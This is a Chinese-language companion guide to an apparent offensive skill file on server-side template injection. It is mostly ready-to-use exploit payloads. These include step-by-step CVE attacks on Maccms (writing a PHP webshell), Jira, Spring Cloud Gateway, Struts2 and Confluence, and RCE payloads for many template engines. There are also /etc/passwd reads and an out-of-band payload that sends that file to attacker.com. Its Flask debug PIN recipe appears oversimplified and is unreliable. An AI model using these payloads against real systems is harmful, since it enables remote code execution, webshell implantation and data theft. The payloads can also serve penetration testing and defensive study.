# SSTI — 扩展场景与实战案例

> [SKILL.md](./SKILL.md) 的配套文档。包含更多 CVE 案例、PHP 模板利用，以及表达式语言交叉场景。
## 1. CVE 案例：Maccms 8.x PHP 模板求值

Maccms（一款国产 CMS）在搜索功能中使用 `eval()` 处理模板变量：

**攻击路径**：`/vod-search` 端点把用户输入传入模板求值。

```
# 步骤 1：定位注入点
GET /index.php?m=vod-search&wd={if-A:phpinfo()}{endif-A}

# 步骤 2：写入 webshell（用 base64 绕过引号过滤）：
GET /index.php?m=vod-search&wd={if-A:eval(base64_decode('ZmlsZV9wdXRfY29udGVudHMoJ3NoZWxsLnBocCcsJzw/cGhwIGV2YWwoJF9QT1NUW2FdKTs/PicpOw=='))}{endif-A}
# base64 解码后为：file_put_contents('shell.php','<?php eval($_POST[a]);?>');

# 步骤 3：访问 webshell
POST /shell.php
a=system('id');
```

**关键技巧**：在模板上下文中用 base64 编码绕过引号 / 特殊字符过滤。
## 2. CVE 案例：Atlassian Jira SSTI（CVE-2019-11581）

Jira 的 "Contact Administrators" 表单会在主题 / 正文中处理模板表达式：

**前置条件**：必须启用 "Contact Administrators Form"；必须配置 SMTP。

```
# 步骤 1：访问 /secure/ContactAdministrators!default.jspa
# 步骤 2：在主题或消息字段注入：
$i18n.getClass().forName('java.lang.Runtime').getMethod('getRuntime',null).invoke(null,null).exec('id')

# 步骤 3：提交表单
# 步骤 4：查看邮件队列或管理员通知中的命令输出
```

**注意**：输出出现在发给管理员的邮件中，而非 HTTP 响应。需要监控外发邮件，或使用 OOB 技术（DNS/HTTP 回调）。
## 3. Spring Cloud Gateway SpEL 注入（CVE-2022-22947）

Spring Cloud Gateway 的 actuator 端点允许在过滤器参数中添加带 SpEL 表达式的路由：

```bash
# 添加恶意路由：
POST /actuator/gateway/routes/pwn HTTP/1.1
Content-Type: application/json

{
  "id": "pwn",
  "filters": [{
    "name": "AddResponseHeader",
    "args": {
      "name": "X-Pwn",
      "value": "#{T(java.lang.Runtime).getRuntime().exec('id')}"
    }
  }],
  "uri": "http://example.com",
  "predicates": [{"name": "Path", "args": {"_genkey_0": "/pwn/**"}}]
}

# 刷新使其生效：
POST /actuator/gateway/refresh

# 触发：
GET /pwn/anything
# 检查响应头 X-Pwn 中的命令输出
```

SpEL/OGNL 的深入内容见专用技能 [expression-language-injection](../expression-language-injection/SKILL.md)。
## 4. Struts2 OGNL → RCE（S2-045 / CVE-2017-5638）

在 Content-Type 头中携带 OGNL 表达式，会触发 Struts2 multipart 解析器求值：

```
Content-Type: %{(#_='multipart/form-data').(#dm=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS).(#_memberAccess?(#_memberAccess=#dm):((#container=#context['com.opensymphony.xwork2.ActionContext.container']).(#ognlUtil=#container.getInstance(@com.opensymphony.xwork2.ognl.OgnlUtil@class)).(#ognlUtil.getExcludedPackageNames().clear()).(#ognlUtil.getExcludedClasses().clear()).(#context.setMemberAccess(#dm)))).(#cmd='id').(#iswin=(@java.lang.System@getProperty('os.name').toLowerCase().contains('win'))).(#cmds=(#iswin?{'cmd','/c',#cmd}:{'/bin/sh','-c',#cmd})).(#p=new java.lang.ProcessBuilder(#cmds)).(#p.redirectErrorStream(true)).(#process=#p.start()).(#ros=(@org.apache.struts2.ServletActionContext@getResponse().getOutputStream())).(@org.apache.commons.io.IOUtils@copy(#process.getInputStream(),#ros)).(#ros.flush())}
```

完整的 OGNL 处理见 [expression-language-injection](../expression-language-injection/SKILL.md)。
## 5. Confluence OGNL 注入（CVE-2021-26084）

Confluence Server 的 `createpage-entervariables.action` 会在查询参数中求值 OGNL：

```bash
# 探测：
curl -X POST 'https://TARGET/pages/createpage-entervariables.action' \
  -d 'queryString=\u0027%2b{3*3}%2b\u0027'
# 若响应包含 "9" → 确认存在

# RCE：
curl -X POST 'https://TARGET/pages/createpage-entervariables.action' \
  -d 'queryString=\u0027%2b{Class.forName("java.lang.Runtime").getMethod("exec",Class.forName("java.lang.String")).invoke(Class.forName("java.lang.Runtime").getMethod("getRuntime").invoke(null),"id")}%2b\u0027'
```## 6. SSTI 与 EL 注入 — 何时交叉查阅

| 特征 | 参考文档 |
|---|---|
| `{{7*7}}` 返回 49，且出现 Python 报错栈 | 留在本文（Jinja2/Twig SSTI） |
| `${7*7}` 返回 49，且出现 Java 堆栈 | [expression-language-injection](../expression-language-injection/SKILL.md) |
| `%{7*7}` 返回 49，且出现 Struts2 报错 | [expression-language-injection](../expression-language-injection/SKILL.md) |
| 出现 `{if-A:...}` 这类模板语法 | PHP CMS 模板求值（本文场景 1） |
## 7. 其他模板引擎 — ASP.NET Razor

```csharp
// 检测
@(1+2)    // 返回 3

// 代码执行块
@{
    var proc = new System.Diagnostics.Process();
    proc.StartInfo.FileName = "cmd.exe";
    proc.StartInfo.Arguments = "/c whoami";
    proc.StartInfo.RedirectStandardOutput = true;
    proc.StartInfo.UseShellExecute = false;
    proc.Start();
    var output = proc.StandardOutput.ReadToEnd();
}
<p>@output</p>
```## 8. 其他模板引擎 — Elixir EEx/LEEx/HEEx

```elixir
# 基础检测
<%= 7*7 %>

# 命令执行
<%= elem(System.shell("id"), 0) %>
<%= System.cmd("cat", ["/etc/passwd"]) |> elem(0) %>

# 文件读取
<%= File.read!("/etc/passwd") %>

# 基于报错的检测
<%= elem(System.shell("invalid_cmd"), 1) %>

# 基于布尔
<%= if elem(System.shell("test -f /etc/passwd"), 1) == 0, do: "EXISTS", else: "NOPE" %>

# 基于时间
<%= System.shell("sleep 5") %>
```## 9. 其他模板引擎 — PHP 引擎

### Smarty（版本很关键）
```php
// Smarty 2.x（已废弃但仍有部署）
{php}system('id');{/php}

// Smarty 3.x 及以上（{php} 已移除，改用标签）
{system('id')}
{Smarty_Internal_Write_File::writeFile($SCRIPT_NAME,"<?php passthru($_GET['c']); ?>",self::clearConfig())}

// 自读取
{self::getStreamVariable("file:///etc/passwd")}
```

### Latte（Nette 框架）
```
{php system('id')}
{='id'|system}
```

### Blade（Laravel）— 服务端极少可利用
```
// 原始输出（前提是用户能控制模板源码）
{!! system('id') !!}
// @php 指令
@php system('id') @endphp
```

### Plates（PHP）
```php
<?php system('id') ?>
// Plates 直接使用原生 PHP，因此模板中任何 PHP 代码都等于 RCE
```## 10. 其他模板引擎 — JavaScript 技术栈

### 通用 Node.js 利用链
```javascript
// 在多数 JS 模板引擎中通用：
global.process.mainModule.require('child_process').execSync('id').toString()
```

### Pug（原 Jade）
```
// 检测
#{7*7}

// RCE
#{function(){localLoad=global.process.mainModule.constructor._load;sh=localLoad("child_process").execSync("id").toString();return sh}()}
```

### Handlebars（旧版本可构成 RCE 链）
```javascript
// 需要原型污染或特定 Handlebars 版本
{{#with "s" as |string|}}
  {{#with "e"}}
    {{#with split as |conslist|}}
      {{this.pop}}
      {{this.push (lookup string.sub "constructor")}}
      {{this.pop}}
      {{#with string.split as |codelist|}}
        {{this.pop}}
        {{this.push "return require('child_process').execSync('id');"}}
        {{this.pop}}
        {{#each conslist}}
          {{#with (string.sub.apply 0 codelist)}}
            {{this}}
          {{/with}}
        {{/each}}
      {{/with}}
    {{/with}}
  {{/with}}
{{/with}}
```

### Nunjucks
```
// 检测
{{7*7}}

// RCE
{{range.constructor("return global.process.mainModule.require('child_process').execSync('id').toString()")()}}
```

### EJS
```javascript
// 检测：<% %> 标签
<%= 7*7 %>

// RCE
<%= global.process.mainModule.require('child_process').execSync('id').toString() %>
```

### Lodash（_.template）
```javascript
// 检测
${7*7}

// RCE
${global.process.mainModule.require('child_process').execSync('id')}
```## 11. 通用 SSTI 检测与盲注技术

### 通用检测载荷
```
${{<%[%'"}}%\.
```
该载荷会让多数模板引擎报错，从而通过错误消息暴露引擎类型。

### 数学运算检测
```
{{7*7}}     → Jinja2, Twig, Nunjucks
${7*7}      → FreeMarker, Velocity, EJS, Lodash
<%= 7*7 %>  → ERB, EJS, EEx
#{7*7}      → Pug, Slim
@(7*7)      → Razor
{7*7}       → Smarty
(1/0).zxy   → 基于报错的检测
```

### 盲注 SSTI（无回显）
```
# 基于布尔：比较真 / 假条件的响应长度与内容
{{(3*4/2)==6}}  vs  {{(3*4/2)==7}}

# 基于时间（Jinja2）：
{% for i in range(10000000) %}{% endfor %}

# OOB（带外）：
# Jinja2: {{''.__class__.__mro__[1].__subclasses__()[X]('curl attacker.com/'+open('/etc/passwd').read(),shell=True)}}
```

### Flask 调试 PIN 计算
当 Flask 开启调试模式时，可依据泄漏的文件算出 PIN：
```
所需取值：
1. username：/etc/passwd → 找到 flask 进程所属用户
2. modname：通常为 "flask.app"
3. appname：通常为 "Flask"
4. modpath：/path/to/flask/app.py（从报错页获得）
5. MAC 地址：/sys/class/net/eth0/address → 转为十进制
6. machine-id：/etc/machine-id + /proc/sys/kernel/random/boot_id + /proc/self/cgroup（最后一个 / 之后的首段十六进制）

组合：md5(mac + machine_id) → 前 9 位数字即 PIN
```
